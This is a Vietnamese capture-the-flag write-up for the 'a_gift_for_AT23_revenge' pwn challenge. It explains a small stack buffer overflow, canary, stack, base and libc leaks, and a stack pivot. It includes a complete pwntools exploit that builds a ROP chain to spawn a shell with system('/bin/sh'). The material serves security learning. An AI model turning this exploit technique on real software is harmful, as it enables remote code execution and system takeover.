# A gift for AT23 revenge
## Source code
```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  init(argc, argv, envp);
  return gift();
}
__int64 gift()
{
  int v1; // [rsp+8h] [rbp-28h]
  int v2; // [rsp+Ch] [rbp-24h]
  char buf[24]; // [rsp+10h] [rbp-20h] BYREF
  unsigned __int64 v4; // [rsp+28h] [rbp-8h]

  v4 = __readfsqword(0x28u);
  v1 = 0;
  puts("Welcome to my small gift!");
  while ( v1 <= 1 )
  {
    printf("> ");
    v2 = read(0, buf, 0x2Au);
    putchar(10);
    if ( v2 < 0 )
      return 0xFFFFFFFFLL;
    printf("My gift: ");
    puts(buf);
    ++v1;
  }
  return 0;
}
```
Code bài này cũng tương tự như bài `a_gift_for_at23` tuy nhiên thay vì cho nhập tận 64 byte thì bây giờ chỉ cho phép nhận 42 byte
## Bug
Vẫn là bug buffer overflow tuy nhiên lần này chỉ overwrite được 2 byte của saved rip; tuy nhiên 2 byte là quá đủ rồi

<img width="481" height="75" alt="image" src="https://github.com/user-attachments/assets/935a08b1-2fc2-4781-b730-67866ffac58a" />

## How to solve
Khúc đầu vẫn là sẽ leak canary và stack tương tự và cũng overwrite 1 byte saved rip để tiếp tục call hàm `gift`

<img width="505" height="62" alt="image" src="https://github.com/user-attachments/assets/2ccd2d32-e8fe-48c5-91ec-93f93f9c1021" />


Ta có thể call `gift` và leak luôn base ở đây 

<img width="538" height="88" alt="image" src="https://github.com/user-attachments/assets/4d323be3-9335-4706-9e4e-c7c5f3c0e03b" />


Đến khúc leak libc thì lúc này mọi thứ không còn dễ dàng là ta đè thẳng đến libc và leak nữa mà ta sẽ phải stack pivot và tính toán sao cho ta có thể leak được libc mà vẫn có thể call `gift` để thực thi ropchain mà vừa không đè bậy bạ dẫn tới lỗi chương trình

<img width="514" height="163" alt="image" src="https://github.com/user-attachments/assets/61249700-7b5a-4bee-881b-43c66c549cf3" />



Đầu tiên mình cho nó stack pivot vào đây để nó chỉ read mà không vô tình đè gì bậy bạ lên stack

<img width="1382" height="73" alt="image" src="https://github.com/user-attachments/assets/f8346fe5-6b17-4f9f-89c7-7e8233448405" />


Ban đầu mình chọn lấy libc tại chỗ y như bài trước tuy nhiên khi chạy thử thì mình thấy giá trị của `int v1; // [rsp+8h] [rbp-28h]` lại vô tình dính vào địa chỉ stack ở trên
- Mà giá trị của tại đó lại vô cùng lớn trong khi v1 là 1 số int dẫn tới chương trình coi nó là một số âm rất lớn, trong khi chương trình cho phép ta nhập vào và loop cho đến khi `v1>=1` dẫn tới loop sẽ gần như vô hạn

<img width="2244" height="230" alt="image" src="https://github.com/user-attachments/assets/577e58e1-61e3-4ea0-ba4e-388f942d584a" />


Sau khi quan sát và tính toán thì mình tìm được vị trí này thỏa mãn cả 3 điều kiện
- Đầu tiên là v1 bằng 0, thứ 2 là có địa chỉ libc, thứ 3 là saved rip cùng với một địa chỉ binary mà chỉ cần overwrite 1 byte là có thể call `gift`

<img width="541" height="75" alt="image" src="https://github.com/user-attachments/assets/da4a3294-1da7-400d-bbe6-ddd5b5f98df6" />

Ta có 2 lần nhập thì lần đầu mình sẽ dùng để leak libc và lần 2 thì sẽ dùng để nhập ropchain và set up lại canary cũng như saved rbp và saved rip để stack pivot sao cho khi stack pivot thì nó sẽ thực thi ropchain của mình

=> Thế là done rồi! Trong giải mình đã giải được bài này 95% nhưng do quan sát và tính toán không kĩ nên không thể hoàn thành trong đúng thời gian của giải
## Solution
```c
#!/usr/bin/python3
from pwn import *

context.binary = exe = ELF('./a_gift_for_AT23_revenge_patched', checksec=False)
libc = ELF('./libc.so.6', checksec=False) 
context.terminal = ["cmd.exe", "/c", "start", "wt.exe", "wsl.exe", "bash", "-c"]

def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript = '''

        c
        ''')

s  = lambda data               : p.send(data)
sl = lambda data               : p.sendline(data)
sa = lambda msg, data          : p.sendafter(msg, data)
sla= lambda msg, data          : p.sendlineafter(msg, data)
r  = lambda nbytes=4096        : p.recv(nbytes)
ru = lambda msg, drop=True     : p.recvuntil(msg, drop=drop)
rl = lambda                    : p.recvline()
ia = lambda                    : p.interactive()

if args.REMOTE:
    p = remote('127.0.0.1', 1337)
else:
    p = process(exe.path)
# GDB()
###            Leak canary,stack          ###
sa(b'> ',b'a'*25)
ru(b'a'*25)
canary=u64(b'\0'+r(7))
print('canary:',hex(canary))
stack_leak=u64(r(6)+b'\0'*2)
print('stack leak:',hex(stack_leak))
sa(b'> ',b'a'*24+p64(canary)+p64(stack_leak)+p8(0xab))
###         Leak base               ###
sa(b'> ',b'a'*40)
ru(b'a'*40)
base_leak=u64(r(6)+b'\0'*2)
print('base leak:',hex(base_leak))
base=base_leak-0x12b0
print('base:',hex(base))
input()
sa(b'> ',b'a'*24+p64(canary)+p64(stack_leak+0xc0)+p8(0x2d))
###          Leak libc          ###
s(b'a'*24)
ru(b'a'*24)
ru(b'a'*24)
libc_leak=u64(r(6)+b'\0'*2)
print('libc leak:',hex(libc_leak))
libc.address=libc_leak-0x2a758
print('libc base:',hex(libc.address))
###           Get shell          ###
poprdi=libc.address+0x000000000003d61d
binsh=next(libc.search(b'/bin/sh'))
system=libc.sym['system']
ret=libc.address+0x00000000000289fe
payload=p64(poprdi)+p64(binsh)+p64(system)
sa(b'> ',payload+p64(canary)+p64(stack_leak+0xa8-16)+p64(base+0x12a0))

ia()

```
## Cách giải khác
Dưới sự gợi ý của author thì em có tìm được thêm một cách nữa dễ dàng hơn rất nhiều mà không cần tính toán quá phức tạp như cách của em.Đó chính là mình sẽ nhảy vào khúc set up v1 bằng 0 rồi mới từ từ đến khúc read và leak libc.

<img width="464" height="46" alt="image" src="https://github.com/user-attachments/assets/8d823c37-55ba-4373-9406-d09386d6ebff" />

Một cách khá đơn giản nhưng không hiểu sao trong giải em lại không nhìn ra được
## Flag
KCSC{https://youtu.be/NbKCJtFkQ4s?si=LufblQNCOrBAUxwb}
## Kiến thức và bài học kinh nghiệm
- Bài này thực sự rèn luyện cho em tính kiên nhẫn.Em đã phải ngồi mò rất lâu, khúc leak thì đơn giản nhưng đến lúc get shell dính cái vòng lặp vô hạn em đã phải ngồi thử rất nhiều chỗ từ binary cho đến stack nhưng vẫn vô vọng
- Thực sự thì trong phòng thi em cực kỳ tâm lý mà còn là giải sắp ra nhưng không ra được nên cực kì mất bình tĩnh, adrenaline tăng cao dẫn tới cố gắng làm xong cho thật nhanh nhưng vì không đủ bình tĩnh để quan sát nên em dành gần nửa thời gian trong phòng thi chỉ để làm bài này
- Khi nhận ra và đổi bài thì đã không còn kịp nữa.Đây thực sự là một bài học kinh nghiệm, nó ảnh hưởng đến mood của em rất nhiều nên khi qua giải bài khác cũng chẳng còn hiệu quả và năng suất bằng.Nên em đã có một kết quả rất đáng thất vọng
